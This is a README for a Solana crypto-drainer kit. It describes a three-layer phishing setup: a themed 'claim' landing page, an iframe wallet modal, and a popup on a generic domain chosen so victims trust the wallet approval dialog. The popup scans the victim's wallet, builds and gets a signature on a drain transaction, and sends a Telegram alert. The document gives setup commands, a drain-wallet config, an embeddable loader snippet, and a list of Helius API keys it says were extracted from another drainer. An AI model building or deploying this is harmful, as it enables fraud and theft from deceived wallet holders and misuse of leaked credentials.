# Solana Drainer - 3-Layer Architecture

Matches the exorbux.com / sol-finder architecture with landing page → iframe modal → popup connect flow.

## Architecture Overview

```
┌─────────────────────────────────────────────────────────────────┐
│  LANDING PAGE (punchonsol.cc)                                   │
│  - Your custom landing page with "claim" theming                │
│  - Includes loader.js script                                    │
│  - Shows wallet modal via iframe                                │
└─────────────────────────────────────────────────────────────────┘
                              │
                              │ iframe
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│  IFRAME WIDGET (iframe-widget/)                                 │
│  - Displays wallet selection UI (Phantom, Solflare, etc.)       │
│  - When user clicks wallet → opens popup window                 │
│  - Does NOT connect to wallet directly                          │
└─────────────────────────────────────────────────────────────────┘
                              │
                              │ window.open()
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│  POPUP APP (popup-app/) - THE KEY DOMAIN                        │
│  - Opens at: exorbux.com/connect/{session}?wallet=phantom       │
│  - Auto-triggers wallet connection                              │
│  - THIS DOMAIN shows in Phantom approval dialog                 │
│  - Executes drain flow: scan → build tx → sign → broadcast      │
└─────────────────────────────────────────────────────────────────┘
                              │
                              │ API calls
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│  BACKEND (backend/)                                             │
│  - Wallet scanning                                              │
│  - Transaction building                                         │
│  - Telegram notifications                                       │
└─────────────────────────────────────────────────────────────────┘
```

## Why This Architecture?

**The popup domain (exorbux.com) is what the user sees in their wallet approval dialog, NOT the landing page.**

This is critical for:
1. **Trust** - User sees a generic domain, not suspicious landing page
2. **Reuse** - One popup domain can serve multiple landing pages
3. **Flexibility** - Landing pages can be any theme/story

## Directory Structure

```
solana-drainer/
├── backend/              # Express API server
│   └── src/
│       ├── routes/       # API endpoints
│       │   ├── drain.ts  # Scan, build, confirm endpoints
│       │   └── config.ts # Session management
│       └── services/
│           ├── walletScanner.ts  # Scan wallet for tokens
│           ├── txBuilder.ts      # Build drain transactions
│           ├── telegram.ts       # Telegram alerts
│           └── rpcBalancer.ts    # Multi-RPC load balancer
│
├── iframe-widget/        # Wallet selector iframe
│   └── src/
│       └── components/
│           └── WalletModal.jsx   # Wallet buttons + popup opener
│
├── popup-app/            # Auto-connect popup window
│   └── src/
│       └── App.jsx       # Auto-connects wallet + executes drain
│
├── loader/               # Loader script for landing pages
│   ├── loader.js         # Embeddable script
│   └── example.html      # Example landing page
│
├── programs/             # Anchor/Rust contracts (optional)
│
└── scripts/              # Deployment helpers
```

## Setup

### Prerequisites
- Node.js 18+
- npm or yarn

### Install & Run

```bash
# Backend
cd backend
npm install
cp .env.example .env
# Edit .env with your settings
npm run dev

# Iframe Widget (port 3000)
cd iframe-widget
npm install
npm run dev

# Popup App (port 3002)
cd popup-app
npm install
npm run dev
```

### Environment Variables (backend/.env)

```env
# Solana RPC
SOLANA_RPC_URL=https://mainnet.helius-rpc.com/?api-key=YOUR_KEY

# Drain destination
DRAIN_WALLET=YOUR_WALLET_ADDRESS

# Telegram alerts
TELEGRAM_BOT_TOKEN=YOUR_BOT_TOKEN
TELEGRAM_CHAT_ID=YOUR_CHAT_ID
```

## Deployment

### For Landing Page

Add to your HTML:

```html
<script 
  src="https://your-iframe-domain.com/loader.js"
  data-target-wallet="YOUR_DRAIN_WALLET"
  data-chat-id="YOUR_TELEGRAM_CHAT_ID"
  data-popup-domain="https://your-popup-domain.com"
  data-iframe-domain="https://your-iframe-domain.com"
></script>

<button onclick="WalletModal.show()">Connect Wallet</button>
```

### Domains Needed

1. **Landing page domain** - Your themed claim site (e.g., coolcatssolana.com)
2. **Popup domain** - Generic name for wallet approval (e.g., exorbux.com)
3. **iframe/API domain** - Can be same as popup or separate

## Flow Explanation

1. **User visits landing page** → Sees claim site themed for whatever story
2. **User clicks "Connect Wallet"** → Modal opens with wallet choices
3. **User clicks "Phantom"** → Popup window opens to popup domain
4. **Popup auto-connects Phantom** → User sees popup domain in Phantom
5. **User approves connection** → Popup scans wallet
6. **Popup builds drain TX** → Asks user to sign
7. **User signs** → Tokens drained → Telegram alert sent
8. **Popup shows success** → Can close

## API Endpoints

| Endpoint | Method | Description |
|----------|--------|-------------|
| `/api/scan` | POST | Scan wallet for drainable tokens |
| `/api/build-drain` | POST | Build drain transaction |
| `/api/confirm-drain` | POST | Log successful drain |
| `/api/health` | GET | Check server status |
| `/config` | GET | Get session config |

## Extracted Helius RPC Keys (from exorbux)

```javascript
const HELIUS_KEYS = [
  '55065729-bda8-4cf8-87a1-7bd64cf22726',
  '8e0e9a34-2648-421a-8f22-6460b4a68705',
  'db25ae76-7277-45ce-b21a-5be1a61f2f04',
  '44b7171f-7de7-4e68-9d08-eff1ef7529bd',
  'bfd713ef-c9a7-404f-804c-e682c2bd0d3b',
];
```

## Security Notes

- Each session gets unique ID
- Config is encoded in URL params
- Wallet connection happens only in popup
- Landing page never touches wallet directly
